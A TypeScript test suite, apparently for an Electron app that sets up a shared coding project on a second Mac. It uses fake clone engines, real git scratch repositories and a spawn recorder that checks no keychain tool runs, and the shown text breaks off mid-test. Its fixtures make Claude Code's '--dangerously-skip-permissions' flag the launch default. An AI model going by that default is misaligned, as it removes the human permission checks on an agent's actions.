/**
 * THE SECOND MAC SETS ITSELF UP, driven (Phase 379, build/p379/SPEC.md D18 to
 * D22, §9.1 rows S1 to S9). Every title begins with its row id.
 *
 * THE WORLD. One Orchestrator join (`mac`'s project `p1`) whose record is a
 * plain object this file keeps, so a "relaunch" reads back exactly the block
 * `../setup.ts` wrote; the member's pulled tree is a list of TreeFiles composed
 * with the hub's own state composers (`../state-files.ts`); the clone engine is
 * a fake with the engine's contract (a dotted temporary sibling, one rename,
 * frames, a cancel that removes the sibling) that clones a bare repository this
 * file made with the SYSTEM git; the scan answers a version; the session core
 * records what it is asked. What is REAL: the confirm records and the joins'
 * seal (`electron` mocked with a reversible seal over a scratch `userData`),
 * the settings store and its danger seal (SK1 to SK6, S8), the shared folder's
 * materializer (`../folder.ts`, so the rules are read back from disk), the keys
 * module's accepted-name reader (`../keys-env.ts`), the client's record reader
 * (`../store.ts`, so the setup block always reads back whole), and the adoption
 * check, which asks git for a folder's origin.
 *
 * PHASE 379.1 (build/p3791/SPEC.md D1 to D7, §6 rows SK1 to SK7): Start is
 * never refused for the Skip all permissions default, the ready line is main's
 * and the argv's, and a press names the line its sheet drew. THE SETTINGS
 * STORE KEEPS ONE LOAD A PROCESS, as the app does, so the rows that read it
 * are ordered on purpose: SK2 (a settings file written by hand) is the first
 * row that asks this file's store, SK3 to SK6, SK8 and SK9 move it only
 * through the store's own write (`updateSettings`), each from a state it sets
 * itself, and SK1 (no settings file at all) loads the module graph again over a
 * fresh `userData` ({@link withFreshGraph}), as a relaunch would. Every press
 * goes through {@link press}, which holds each answer to Start's three keys
 * (SK7). THE FIX ROUND adds SK8 (a press from another window while Start makes
 * the session, or after it) and SK9, which writes an `agents.json` for Claude
 * Code into this file's scratch `userData` and confirms it through the REAL
 * overlay store and confirm gate, removing both in a `finally`.
 *
 * `node:child_process` is wrapped so every spawn is recorded and then run: S8
 * reads that no `security` (the keychain tool a sign-in check would run) and no
 * keychain argument is ever spawned on the path. Every path and name is
 * invented; nothing reaches past this file's scratch folders; no agent runs.
 */

import { execFileSync as realExecFileSync } from 'node:child_process';
import { existsSync, lstatSync, mkdirSync, mkdtempSync, readFileSync, readdirSync, renameSync, rmSync, statSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { basename, join } from 'node:path';
import ts from 'typescript';
import { afterAll, afterEach, describe, expect, it, vi } from 'vitest';

import type { CloneStartInput } from '@shared/ipc/projects';
import type { SharedReviewPending, SharedSetup, SharedStartResult } from '@shared/ipc/sharing';
import type { CreateSessionInput, Project, Session } from '@shared/types';

const hoisted = vi.hoisted(() => ({
  userData: '',
  spawned: [] as string[][],
  logs: [] as unknown[][]
}));

const SEAL_MARK = '--tortie-p379-setup--';

vi.mock('electron', () => ({
  app: { getPath: () => hoisted.userData, isReady: () => true, isPackaged: false },
  safeStorage: {
    isEncryptionAvailable: () => true,
    encryptString: (text: string) => Buffer.from(`${SEAL_MARK}${text}`, 'utf8'),
    decryptString: (buf: Buffer) => {
      const text = buf.toString('utf8');
      if (!text.startsWith(SEAL_MARK)) throw new Error('not ours');
      return text.slice(SEAL_MARK.length);
    }
  },
  BrowserWindow: { getAllWindows: () => [] }
}));

vi.mock('../../log', async (importOriginal) => {
  const real = await importOriginal<typeof import('../../log')>();
  const record =
    (level: string) =>
    (...args: unknown[]): void => {
      hoisted.logs.push([level, ...args]);
    };
  return {
    ...real,
    getLog: () => ({ error: record('error'), warn: record('warn'), info: record('info'), debug: record('debug') })
  };
});

vi.mock('node:child_process', async (importOriginal) => {
  const real = await importOriginal<typeof import('node:child_process')>();
  const note = (command: unknown, args: unknown): void => {
    hoisted.spawned.push([String(command), ...(Array.isArray(args) ? args.map((a) => String(a)) : [])]);
  };
  return {
    ...real,
    spawn: ((command: string, args?: readonly string[], options?: object) => {
      note(command, args);
      return real.spawn(command, (args ?? []) as string[], (options ?? {}) as Parameters<typeof real.spawn>[2]);
    }) as typeof real.spawn,
    spawnSync: ((command: string, args?: readonly string[], options?: object) => {
      note(command, args);
      return real.spawnSync(command, (args ?? []) as string[], (options ?? {}) as Parameters<typeof real.spawnSync>[2]);
    }) as typeof real.spawnSync,
    execFile: ((command: string, ...rest: unknown[]) => {
      note(command, Array.isArray(rest[0]) ? rest[0] : []);
      return (real.execFile as (...a: unknown[]) => unknown)(command, ...rest);
    }) as typeof real.execFile,
    execFileSync: ((command: string, ...rest: unknown[]) => {
      note(command, Array.isArray(rest[0]) ? rest[0] : []);
      return (real.execFileSync as (...a: unknown[]) => unknown)(command, ...rest);
    }) as typeof real.execFileSync,
    exec: ((command: string, ...rest: unknown[]) => {
      note(command, []);
      return (real.exec as (...a: unknown[]) => unknown)(command, ...rest);
    }) as typeof real.exec,
    execSync: ((command: string, ...rest: unknown[]) => {
      note(command, []);
      return (real.execSync as (...a: unknown[]) => unknown)(command, ...rest);
    }) as typeof real.execSync
  };
});

const SCRATCH = mkdtempSync(join(tmpdir(), 'p379-setup-'));
hoisted.userData = join(SCRATCH, 'userData');
mkdirSync(hoisted.userData, { recursive: true });

// The SYSTEM git, with no config of his or of the system read, for every
// spawn of this file AND of the code under test (the adoption check).
process.env['GIT_CONFIG_NOSYSTEM'] = '1';
process.env['GIT_CONFIG_GLOBAL'] = '/dev/null';
const GIT_ENV = { ...process.env, GIT_CONFIG_NOSYSTEM: '1', GIT_CONFIG_GLOBAL: '/dev/null', GIT_TERMINAL_PROMPT: '0' };
const git = (cwd: string, args: string[]): string =>
  realExecFileSync('git', args, { cwd, env: GIT_ENV, stdio: ['ignore', 'pipe', 'pipe'] }).toString().trim();

// `let`, because SK1 points them at a fresh module graph for its own run and puts these back after (withFreshGraph).
let setup = await import('../setup');
let stateFiles = await import('../state-files');
let keysEnv = await import('../keys-env');
let storeMod = await import('../store');
let confirmRecord = await import('../../config/confirm-record');
let settingsStore = await import('../../settings/store');
const credentials = await import('../../credentials');
// SK9 (the fix round): the agents overlay and its confirm gate, real, over this file's scratch userData.
const configStore = await import('../../config/store');
const configPaths = await import('../../config/paths');
const configConfirm = await import('../../config/confirm');
const configOverlay = await import('../../config/overlay');
// The renderer's words file is strings and pure composers alone, so main's test reads it to hold main's spellings equal.
const rendererCopy = await import('../../../renderer/sharing/sharing-copy');

type SetupDeps = import('../setup').SetupDeps;
type SetupCloneSink = import('../setup').SetupCloneSink;
type TreeFile = import('../state-files').TreeFile;

// ---------------------------------------------------------------------------
// Fixtures: every path and name invented
// ---------------------------------------------------------------------------

const JOIN_ID = '0123456789abcdef';
const FROM = 'mac';
const NAME = 'p1';
const REMOTE = 'https://example.invalid/someone/p1.git';
const JOINED_AT = 1_800_000_000_000;
const HIS_MEMBER = stateFiles.memberIdOf('his-door-signing-key');
const VERSION_LINE = '2.1.226 (Claude Code)';
/** Claude Code's Skip all permissions, spelled here, as the Settings window seals it. */
const SKIP = '--dangerously-skip-permissions';
/** Main's ready line when the argv Start would hand holds it (Phase 379.1, D3), spelled here. */
const SEALED_LINE = 'Starts without permission prompts.';
/** The parent's refusal, which no longer exists anywhere (SK7). */
const PARENT_REFUSAL = 'Turn on Skip all permissions for Claude Code in Launch defaults first.';

/** A bare repository with one commit: what the fake engine clones "from the remote". */
function makeBare(root: string): string {
  const work = join(root, 'seed');
  mkdirSync(work, { recursive: true });
  git(work, ['init', '--quiet', '-b', 'main']);
  writeFileSync(join(work, 'README.md'), 'p1\n');
  git(work, ['-c', 'user.name=t', '-c', 'user.email=t@invalid', 'add', 'README.md']);
  git(work, ['-c', 'user.name=t', '-c', 'user.email=t@invalid', 'commit', '--quiet', '-m', 'one']);
  const bare = join(root, 'p1.git');
  git(root, ['clone', '--quiet', '--bare', work, bare]);
  return bare;
}

/** A member tree: `state/project.json`, claims and the rules half, each in the hub's own canonical bytes. */
function treeOf(rules: Record<string, string>, claims: string[], remote: string | null = REMOTE, tip = 'a'.repeat(40)): { tip: string; files: TreeFile[] } {
  const files: TreeFile[] = [
    { path: 'state/project.json', text: stateFiles.projectText({ branch: 'main', member: HIS_MEMBER, name: NAME, remote }) }
  ];
  for (const key of claims) {
    files.push({ path: `state/claims/${key}.json`, text: stateFiles.claimText({ key, member: HIS_MEMBER, since: JOINED_AT, stage: 'build' }) });
  }
  for (const [path, text] of Object.entries(rules)) files.push({ path: `rules/${path}`, text });
  return { tip, files };
}

/** A project.json carrying an http remote, composed in canonical bytes the reader still refuses. */
function httpTree(): { tip: string; files: TreeFile[] } {
  const project = stateFiles.canonicalStateText({ branch: 'main', member: HIS_MEMBER, name: NAME, remote: 'http://example.invalid/someone/p1.git' });
  return { tip: 'b'.repeat(40), files: [{ path: 'state/project.json', text: project }, { path: 'rules/a.md', text: 'one\n' }] };
}

const RULES_V1 = { 'a.md': 'one\n', 'shapes/build.js': 'const x = 1;\n' };

/** The engine's contract, faked: a dotted temporary sibling, frames, one rename, a cancel that removes the sibling. */
class FakeCloner {
  readonly starts: CloneStartInput[] = [];
  readonly cancels: string[] = [];
  readonly preflights: string[] = [];
  readonly temps = new Map<string, string>();
  hold: Promise<void> | null = null;
  preflightRefusal: string | null = null;
  disposed = 0;
  constructor(private readonly bare: string) {}
  async start(input: CloneStartInput, sink: SetupCloneSink): Promise<string> {
    this.starts.push(input);
    const temp = mkdtempSync(join(input.parentDir, '.tortie-clone-'));
    this.temps.set(input.cloneId, temp);
    void this.run(input, sink, temp);
    return input.cloneId;
  }
  private async run(input: CloneStartInput, sink: SetupCloneSink, temp: string): Promise<void> {
    const send = (frame: Parameters<SetupCloneSink['send']>[1]): void => {
      if (sink.alive()) sink.send(input.cloneId, frame);
    };
    send({ cloneId: input.cloneId, phase: 'starting' });
    send({ cloneId: input.cloneId, phase: 'receiving', percent: 62, done: 62, total: 100, bytes: '1.20 MiB' });
    if (this.hold !== null) await this.hold;
    if (this.cancels.includes(input.cloneId)) {
      rmSync(temp, { recursive: true, force: true });
      send({ cloneId: input.cloneId, done: true, cancelled: true });
      return;
    }
    rmSync(temp, { recursive: true, force: true });
    git(input.parentDir, ['clone', '--quiet', this.bare, temp]);
    git(temp, ['remote', 'set-url', 'origin', input.url]);
    const final = join(input.parentDir, input.name);
    renameSync(temp, final);
    send({ cloneId: input.cloneId, done: true, path: final, project: { id: `p-${input.name}`, path: final, name: input.name } });
  }
  /** SIGTERM, as the engine sends it: its temporary sibling is removed at once. */
  cancel(cloneId: string): void {
    this.cancels.push(cloneId);
    const temp = this.temps.get(cloneId);
    if (temp !== undefined) rmSync(temp, { recursive: true, force: true });
  }
  async dispose(): Promise<void> {
    this.disposed += 1;
  }
  async preflight(input: { raw: string }): Promise<{ url: string; host: string }> {
    this.preflights.push(input.raw);
    if (this.preflightRefusal !== null) {
      const err = new Error(JSON.stringify({ code: 'GIT_FAILED', message: this.preflightRefusal, kind: 'notFound' })) as Error & {
        payload?: unknown;
      };
      err.payload = { code: 'GIT_FAILED', message: this.preflightRefusal };
      throw err;
    }
    return { url: input.raw, host: 'example.invalid' };
  }
}

/** The session core, recording. */
class FakeCore {
  readonly projects: Project[] = [];
  readonly created: CreateSessionInput[] = [];
  readonly added: string[] = [];
  /** SK6: an add the test holds open, so a setting can move while Start waits on it. */
  hold: Promise<void> | null = null;
  /** SK8 (the fix round): a create the test holds open, so another window can press while Start makes the session. */
  createHold: Promise<void> | null = null;
  listProjects(): Project[] {
    return [...this.projects];
  }
  listSessions(): Session[] {
    return [];
  }
  async addProject(path: string): Promise<Project> {
    this.added.push(path);
    if (this.hold !== null) await this.hold;
    const known = this.projects.find((p) => p.path === path);
    if (known !== undefined) return known;
    const project: Project = { id: `p-${String(this.projects.length + 1)}`, path, name: basename(path) };
    this.projects.push(project);
    return project;
  }
  async createSession(input: CreateSessionInput): Promise<Session> {
    this.created.push(input);
    const id = `local-${String(this.created.length)}`;
    if (this.createHold !== null) await this.createHold;
    return { id, name: input.name, projectPath: input.projectPath } as unknown as Session;
  }
}

interface World {
  root: string;
  home: string;
  bare: string;
  record: { setup: unknown; clone: string };
  tree: { tip: string; files: TreeFile[] } | null;
  names: string[] | null;
  installed: boolean;
  cloner: FakeCloner;
  core: FakeCore;
  reports: [string, string, number | null][];
  ready: string[];
  /** What the join record held when the coordinator was told the clone is in place. */
  readyRecord: { clone: string; code: string | undefined }[];
  saves: number;
  moved: ((joinId: string) => void) | null;
  left: ((joinId: string) => void) | null;
  setups: SharedSetup[];
  reviews: SharedReviewPending[];
  name: string;
}

let worlds = 0;

/** A fresh world: its own home, bare repository and record. */
function makeWorld(over: { name?: string } = {}): World {
  worlds += 1;
  const root = join(SCRATCH, `w${String(worlds)}`);
  const home = join(root, 'home');
  mkdirSync(home, { recursive: true });
  const bare = makeBare(root);
  const name = over.name ?? NAME;
  return {
    root,
    home,
    bare,
    record: { setup: null, clone: storeMod.cloneFolderFor(name.startsWith('.') ? 'p1' : name, home) ?? join(home, 'p1') },
    tree: null,
    names: null,
    installed: true,
    cloner: new FakeCloner(bare),
    core: new FakeCore(),
    reports: [],
    ready: [],
    readyRecord: [],
    saves: 0,
    moved: null,
    left: null,
    setups: [],
    reviews: [],
    name
  };
}

/**
 * The setup's seams over a world. `real` keeps the settings store's own answers
 * for the launch defaults and the capture default; `vault` keeps the keys
 * module's own reader of the second family of slots. A fake world's launch
 * defaults hold Skip all permissions, as a sealed person's do, so its ready
 * line is main's and every press below names it.
 */
function depsOf(w: World, real = false, vault = false): Partial<SetupDeps> {
  const fake: Partial<SetupDeps> = real ? {} : { launchArgs: () => [SKIP], capture: () => false };
  if (!vault) fake.keyNames = async () => w.names;
  return {
    ...fake,
    now: () => Date.now(),
    home: () => w.home,
    join: (id) =>
      id === JOIN_ID ? { id, from: FROM, name: w.name, joinedAt: JOINED_AT, clone: w.record.clone, setup: w.record.setup } : null,
    joinIds: () => [JOIN_ID],
    saveJoin: (_id, change) => {
      // The client's own reader decides whether the block would read back whole.
      const block = storeMod.sharedOrchestratorOf({ clone: change.clone ?? w.record.clone, give: 'read', setup: change.setup, keysGen: 0 });
      if (block === null) return false;
      w.record = { setup: block.setup, clone: block.clone };
      w.saves += 1;
      return true;
    },
    tree: () => w.tree,
    claudeVersion: async () => ({ installed: w.installed, version: w.installed ? VERSION_LINE : null }),
    cloner: () => w.cloner,
    core: () => w.core,
    acceptedPath: (id) => join(w.root, 'accepted', `${id}.json`),
    report: (id, step, percent) => {
      w.reports.push([id, step, percent]);
    },
    cloneReady: (id) => {
      w.ready.push(id);
      w.readyRecord.push({ clone: w.record.clone, code: setup.setupRecordOf(w.record.setup)?.rows.find((r) => r.id === 'code')?.state });
    },
    onPulled: (cb) => {
      w.moved = cb;
      return () => {
        w.moved = null;
      };
    },
    onLeft: (cb) => {
      w.left = cb;
      return () => {
        w.left = null;
      };
    },
    onSettings: () => () => undefined
  };
}

/** Begin a world's setup with its listeners. */
function begin(w: World, real = false, vault = false): void {
  setup.configureSetup(depsOf(w, real, vault));
  setup.onSetup((s) => w.setups.push(s));
  setup.onReview((p) => w.reviews.push(p));
  setup.beginSetup(JOIN_ID);
}

async function until(test: () => boolean, ms = 8_000): Promise<void> {
  const end = Date.now() + ms;
  while (!test()) {
    if (Date.now() > end) throw new Error('timed out waiting');
    await new Promise((resolve) => setTimeout(resolve, 5));
  }
}

const now = (): SharedSetup => {
  const s = setup.setupFor(JOIN_ID);
  if (s === null) throw new Error('no setup');
  return s;
};
const row = (id: string): SharedSetup['rows'][number] => {
  const r = now().rows.find((x) => x.id === id);
  if (r === undefined) throw new Error(`no row ${id}`);
  return r;
};
const hhmm = (at: number): string => {
  const d = new Date(at);
  return `${String(d.getHours()).padStart(2, '0')}:${String(d.getMinutes()).padStart(2, '0')}`;
};

/** A world whose setup is ready to Start: the tree, a done clone, the scan. */
async function readyWorld(over: { name?: string; real?: boolean; names?: string[] | null } = {}): Promise<World> {
  const w = makeWorld(over);
  w.tree = treeOf(RULES_V1, ['553']);
  w.names = over.names === undefined ? ['P379A_API_KEY', 'P379B_TOKEN'] : over.names;
  begin(w, over.real === true);
  await until(() => now().ready && row('keys').state === (w.names === null ? 'next' : 'done'));
  return w;
}

/** Start's answer has exactly these keys, whatever it says (SK7). */
const START_KEYS = ['ok', 'sentence', 'sessionId'];
/** A press over a line main does not draw now, or not the line of the press whose session it would be: no sentence (D6, the fix round). */
const REFUSED_SILENTLY = { ok: false, sessionId: null, sentence: null };
/** Answers held to {@link START_KEYS} across the whole file. */
let answersRead = 0;

/**
 * EVERY PRESS OF THIS FILE: Start over what a sheet read, the version, the
 * names and the line it drew (Phase 379.1, D6), each answer held to Start's
 * three keys before it is handed back (SK7).
 */
async function press(input: { joinId: string; versionRead: string; namesRead: string[]; lineRead: string | null }): Promise<SharedStartResult> {
  const answer = await setup.startOrchestrator(input);
  expect(Object.keys(answer).sort(), `SK7: Start answered ${JSON.stringify(answer)}`).toEqual(START_KEYS);
  answersRead += 1;
  return answer;
}

/** A press over the review main shows now and the line the setup draws now, as a sheet that read both would make. */
function pressNow(over: { versionRead?: string; namesRead?: string[] } = {}): Promise<SharedStartResult> {
  const review = setup.review(JOIN_ID);
  return press({
    joinId: JOIN_ID,
    versionRead: over.versionRead ?? review?.version ?? '',
    namesRead: over.namesRead ?? review?.keyNames ?? [],
    lineRead: now().line
  });
}

/** Until no setup has been published for `ms`: a ready world's passes have settled. */
async function quiet(w: World, ms = 150): Promise<void> {
  let last = -1;
  while (last !== w.setups.length) {
    last = w.setups.length;
    await new Promise((resolve) => setTimeout(resolve, ms));
  }
}

/** Nothing recorded, kept, materialized or created for the join: a press that started nothing. */
function nothingStarted(w: World): void {
  expect(w.core.created).toEqual([]);
  const records = confirmRecord.readConfirmRecords('x').rows;
  expect(records[setup.sharedRulesRecordId(JOIN_ID)]).toBeUndefined();
  expect(records[keysEnv.sharedKeysRecordId(JOIN_ID)]).toBeUndefined();
  expect(existsSync(join(w.root, 'accepted', `${JOIN_ID}.json`))).toBe(false);
  expect(existsSync(join(w.home, 'p1', '.tortie-shared'))).toBe(false);
  expect(setup.setupFor(JOIN_ID)?.started).toBe(false);
}

/** The setup's seams over a world with the module's OWN settings subscription: the real `onSettingsUpdated` (SK4, SK5). */
function beginFollowing(w: World): void {
  const seams: Partial<SetupDeps> = { ...depsOf(w, true) };
  delete seams.onSettings;
  setup.configureSetup(seams);
  setup.onSetup((s) => w.setups.push(s));
  setup.onReview((p) => w.reviews.push(p));
  setup.beginSetup(JOIN_ID);
}

/**
 * A RELAUNCH'S FIRST LOAD (SK1). The settings store keeps one load for the
 * life of the process, so a row about a Mac with no settings file at all loads
 * the module graph again over a fresh `userData` that holds none, runs with
 * this file's module bindings pointed at that graph, and puts this file's own
 * back after, whatever happened.
 */
async function withFreshGraph(body: () => Promise<void>): Promise<void> {
  const kept = { userData: hoisted.userData, setup, stateFiles, keysEnv, storeMod, confirmRecord, settingsStore };
  hoisted.userData = mkdtempSync(join(SCRATCH, 'fresh-'));
  vi.resetModules();
  try {
    setup = await import('../setup');
    stateFiles = await import('../state-files');
    keysEnv = await import('../keys-env');
    storeMod = await import('../store');
    confirmRecord = await import('../../config/confirm-record');
    settingsStore = await import('../../settings/store');
    await body();
  } finally {
    setup.resetSetupForTests();
    confirmRecord.writeConfirmRecords({});
    ({ setup, stateFiles, keysEnv, storeMod, confirmRecord, settingsStore } = kept);
    hoisted.userData = kept.userData;
  }
}

afterEach(() => {
  setup.resetSetupForTests();
  // Every world uses the one join id: its acceptances go with it.
  confirmRecord.writeConfirmRecords({});
});

/**
 * What a module's CODE names, read with the TypeScript parser so a comment can
 * neither hide a call nor trip a rule: its import specifiers, every string, the
 * callee of every call, and whether it writes `process.env`.
 */
function codeFacts(path: string): { imports: string[]; strings: string[]; callees: string[]; envWrites: number } {
  const source = ts.createSourceFile(path, readFileSync(path, 'utf8'), ts.ScriptTarget.Latest, true, ts.ScriptKind.TS);
  const facts = { imports: [] as string[], strings: [] as string[], callees: [] as string[], envWrites: 0 };
  const isProcessEnv = (node: ts.Node): boolean =>
    ts.isPropertyAccessExpression(node) && node.name.text === 'env' && ts.isIdentifier(node.expression) && node.expression.text === 'process';
  const visit = (node: ts.Node): void => {
    if (ts.isImportDeclaration(node) && ts.isStringLiteral(node.moduleSpecifier)) facts.imports.push(node.moduleSpecifier.text);
    if (ts.isStringLiteral(node) || ts.isNoSubstitutionTemplateLiteral(node)) facts.strings.push(node.text);
    if (ts.isTemplateExpression(node)) {
      facts.strings.push(node.head.text);
      for (const span of node.templateSpans) facts.strings.push(span.literal.text);
    }
    if (ts.isCallExpression(node)) {
      const callee = node.expression;
      // A bare callee is an imported function; a method of a regular expression (`.exec`) is not a process.
      if (ts.isIdentifier(callee)) facts.callees.push(callee.text);
      else if (ts.isPropertyAccessExpression(callee) && !ts.isRegularExpressionLiteral(callee.expression)) facts.callees.push(callee.name.text);
    }
    if (
      ts.isBinaryExpression(node) &&
      node.operatorToken.kind === ts.SyntaxKind.EqualsToken &&
      (ts.isPropertyAccessExpression(node.left) || ts.isElementAccessExpression(node.left)) &&
      isProcessEnv(node.left.expression)
    ) {
      facts.envWrites += 1;
    }
    ts.forEachChild(node, visit);
  };
  visit(source);
  return facts;
}

afterAll(() => {
  rmSync(SCRATCH, { recursive: true, force: true });
});

// ---------------------------------------------------------------------------
// S1: the six rows from a fresh join
// ---------------------------------------------------------------------------

describe('S1: the six rows', () => {
  it('S1: a fresh join draws the six rows in order, then each moves to done as its fact arrives', async () => {
    const w = makeWorld();
    begin(w);
    const first = now();
    expect(first.rows.map((r) => r.id)).toEqual(['joined', 'folder', 'remote', 'code', 'keys', 'claude']);
    expect(first.joinId).toBe(JOIN_ID);
    expect(first.name).toBe(NAME);
    expect(first.from).toBe(FROM);
    expect(row('joined')).toMatchObject({ state: 'done', label: `Joined ${FROM}`, detail: hhmm(JOINED_AT) });
    expect(row('folder')).toMatchObject({ state: 'running', label: 'Shared folder' });
    expect(row('remote')).toMatchObject({ state: 'next', label: 'Remote', detail: 'next' });
    expect(row('code')).toMatchObject({ state: 'next', label: 'Code', detail: 'next' });
    expect(row('keys')).toMatchObject({ state: 'next', label: 'Keys', detail: `waiting for ${FROM}` });
    expect(first.ready).toBe(false);
    expect(first.started).toBe(false);
    // The scan answers: the version's number alone, never a sign-in.
    await until(() => row('claude').state === 'done');
    expect(row('claude')).toMatchObject({ label: 'Claude Code', detail: '2.1.226' });
    // The first pull lands.
    w.tree = treeOf(RULES_V1, ['553', 'release']);
    w.moved?.(JOIN_ID);
    await until(() => row('code').state === 'done');
    expect(row('folder')).toMatchObject({ state: 'done', detail: 'rules 2 · 1 phase held' });
    expect(row('remote')).toMatchObject({ state: 'done', label: 'example.invalid', detail: 'can read' });
    expect(row('code')).toMatchObject({ state: 'done', detail: '~/p1', percent: null, sub: null });
    expect(w.cloner.preflights).toEqual([REMOTE]);
    expect(w.cloner.starts).toHaveLength(1);
    expect(w.cloner.starts[0]).toMatchObject({ url: REMOTE, parentDir: w.home, name: 'p1' });
    expect(now().ready).toBe(true);
    expect(row('keys').state).toBe('next');
    // Keys arrive.
    w.names = ['P379A_API_KEY', 'P379B_TOKEN'];
    w.moved?.(JOIN_ID);
    await until(() => row('keys').state === 'done');
    expect(row('keys').detail).toBe(`2 from ${FROM}, sealed`);
    // His Mac's hub was told each step once, in order.
    const steps = w.reports.map((r) => r[1]);
    expect(steps[0]).toBe('folder');
    expect(steps).toContain('code');
    expect(steps[steps.length - 1]).toBe('ready');
    expect(new Set(w.reports.map((r) => r[0]))).toEqual(new Set([JOIN_ID]));
  });

  it('S1: Claude Code not installed reads "not installed" and holds Start', async () => {
    const w = makeWorld();
    w.installed = false;
    w.tree = treeOf(RULES_V1, []);
    begin(w);
    await until(() => row('code').state === 'done' && row('claude').state === 'failed');
    expect(row('claude').detail).toBe('not installed');
    expect(now().ready).toBe(false);
  });

  it('S1: a preflight the engine refuses draws the engine\'s own sentence and clones nothing', async () => {
    const w = makeWorld();
    w.cloner.preflightRefusal = 'Tortie could not find that repository.';
    w.tree = treeOf(RULES_V1, []);
    begin(w);
    await until(() => row('remote').state === 'failed');
    expect(row('remote')).toMatchObject({ label: 'example.invalid', detail: 'Tortie could not find that repository.' });
    expect(row('code').state).toBe('next');
    expect(w.cloner.starts).toHaveLength(0);
  });
});

// ---------------------------------------------------------------------------
// S2: each row against the disk and git, at three moments
// ---------------------------------------------------------------------------

describe('S2: the rows are true', () => {
  it('S2: before the pull, while cloning, and once cloned, each row says what the disk and git say', async () => {
    const w = makeWorld();
    let release: () => void = () => undefined;
    w.cloner.hold = new Promise<void>((resolve) => {
      release = resolve;
    });
    begin(w);
    const target = join(w.home, 'p1');
    // Moment 1: nothing pulled. No folder, nothing in the home.
    expect(row('folder').state).toBe('running');
    expect(row('code').state).toBe('next');
    expect(existsSync(target)).toBe(false);
    expect(readdirSync(w.home)).toEqual([]);
    // Moment 2: the tree is here and the clone is under way.
    w.tree = treeOf(RULES_V1, ['553', '554']);
    w.moved?.(JOIN_ID);
    await until(() => row('code').state === 'running' && row('code').percent === 62);
    expect(row('folder').detail).toBe(`rules ${String(Object.keys(RULES_V1).length)} · 2 phases held`);
    expect(row('code')).toMatchObject({ detail: 'cloning · 62%', sub: '1.20 MiB, into ~/p1' });
    // The final folder does not exist while the engine works: only its dotted sibling.
    expect(existsSync(target)).toBe(false);
    expect(readdirSync(w.home).every((n) => n.startsWith('.tortie-clone-'))).toBe(true);
    expect(w.ready).toEqual([]);
    // Moment 3: the clone is whole.
    release();
    await until(() => row('code').state === 'done');
    expect(statSync(join(target, '.git')).isDirectory()).toBe(true);
    expect(git(target, ['rev-parse', 'HEAD'])).toBe(git(w.bare, ['rev-parse', 'HEAD']));
    expect(git(target, ['config', '--get', 'remote.origin.url'])).toBe(REMOTE);
    expect(readdirSync(w.home)).toEqual(['p1']);
    // The record holds the folder, done, before the coordinator is told the clone is in place.
    expect(w.record.clone).toBe(target);
    expect(w.ready).toEqual([JOIN_ID]);
    expect(w.readyRecord).toEqual([{ clone: target, code: 'done' }]);
    expect(w.core.added).toEqual([]);
  });

  it('S2: an existing clone of the share\'s remote at ~/<name> is adopted: nothing is cloned', async () => {
    const w = makeWorld();
    const target = join(w.home, 'p1');
    git(w.home, ['clone', '--quiet', w.bare, target]);
    git(target, ['remote', 'set-url', 'origin', 'git@example.invalid:someone/p1.git']);
    // The join recorded the first free folder, as the client's own rule says.
    w.record.clone = storeMod.cloneFolderFor('p1', w.home) ?? '';
    expect(w.record.clone).toBe(join(w.home, 'p1-2'));
    w.tree = treeOf(RULES_V1, []);
    begin(w);
    await until(() => row('code').state === 'done');
    expect(row('code').detail).toBe('~/p1');
    expect(w.cloner.starts).toHaveLength(0);
    expect(w.core.added).toEqual([target]);
    expect(w.record.clone).toBe(target);
    expect(existsSync(join(w.home, 'p1-2'))).toBe(false);
    expect(w.ready).toEqual([JOIN_ID]);
    // The coordinator reads the ADOPTED folder from the record, never the one the join first named.
    expect(w.readyRecord).toEqual([{ clone: target, code: 'done' }]);
  });

  it('S2: a folder at ~/<name> that is another project is never adopted nor touched: the next free folder is cloned', async () => {
    const w = makeWorld();
    const other = join(w.home, 'p1');
    mkdirSync(other);
    git(other, ['init', '--quiet', '-b', 'main']);
    git(other, ['remote', 'add', 'origin', 'https://example.invalid/someone-else/q.git']);
    const before = git(other, ['status', '--porcelain', '--ignored']);
    w.record.clone = storeMod.cloneFolderFor('p1', w.home) ?? '';
    w.tree = treeOf(RULES_V1, []);
    begin(w);
    await until(() => row('code').state === 'done');
    expect(row('code').detail).toBe('~/p1-2');
    expect(w.cloner.starts[0]).toMatchObject({ parentDir: w.home, name: 'p1-2' });
    expect(git(other, ['status', '--porcelain', '--ignored'])).toBe(before);
    expect(existsSync(join(other, '.tortie-shared'))).toBe(false);
  });

  it('S2: a project name led by a dot never becomes a dot folder in the home', async () => {
    const w = makeWorld({ name: '.zsh-hooks' });
    w.record.clone = join(w.home, '.zsh-hooks');
    w.tree = treeOf(RULES_V1, []);
    begin(w);
    await until(() => row('code').state === 'done');
    expect(w.cloner.starts[0]?.name).toBe('p1');
    expect(existsSync(join(w.home, '.zsh-hooks'))).toBe(false);
    expect(row('code').detail).toBe('~/p1');
  });
});

// ---------------------------------------------------------------------------
// S3: a relaunch keeps the rows; an interrupted clone leaves nothing and starts again
// ---------------------------------------------------------------------------

describe('S3: a relaunch', () => {
  it('S3: the rows come back from the join record, and an interrupted clone starts again into the same folder', async () => {
    const w = makeWorld();
    w.cloner.hold = new Promise<void>(() => undefined); // the clone never finishes in this run
    w.tree = treeOf(RULES_V1, ['553']);
    begin(w);
    await until(() => row('code').state === 'running');
    await until(() => w.saves > 0 && setup.setupRecordOf(w.record.setup)?.rows.find((r) => r.id === 'code')?.state === 'running');
    const kept = setup.setupRecordOf(w.record.setup);
    expect(kept).not.toBeNull();
    expect(kept?.rows.map((r) => [r.id, r.state])).toEqual([
      ['joined', 'done'],
      ['folder', 'done'],
      ['remote', 'done'],
      ['code', 'running'],
      ['keys', 'next'],
      ['claude', 'done']
    ]);
    expect(kept?.remote).toBe(REMOTE);
    expect(kept?.folder).toBe(join(w.home, 'p1'));
    // Within the client's own bound, read back whole by its own reader.
    expect(Buffer.byteLength(JSON.stringify(w.record.setup), 'utf8')).toBeLessThanOrEqual(16_384);
    expect(storeMod.sharedOrchestratorOf({ clone: w.record.clone, give: 'read', setup: w.record.setup, keysGen: 0 })).not.toBeNull();

    // The relaunch: this run ends (its clone cancelled, its temporary sibling gone) ...
    const firstTemp = w.cloner.temps.get(w.cloner.starts[0]?.cloneId ?? '') ?? '';
    setup.resetSetupForTests();
    await until(() => !existsSync(firstTemp));
    expect(existsSync(join(w.home, 'p1'))).toBe(false);
    // ... and the next one draws the kept rows before anything is asked again.
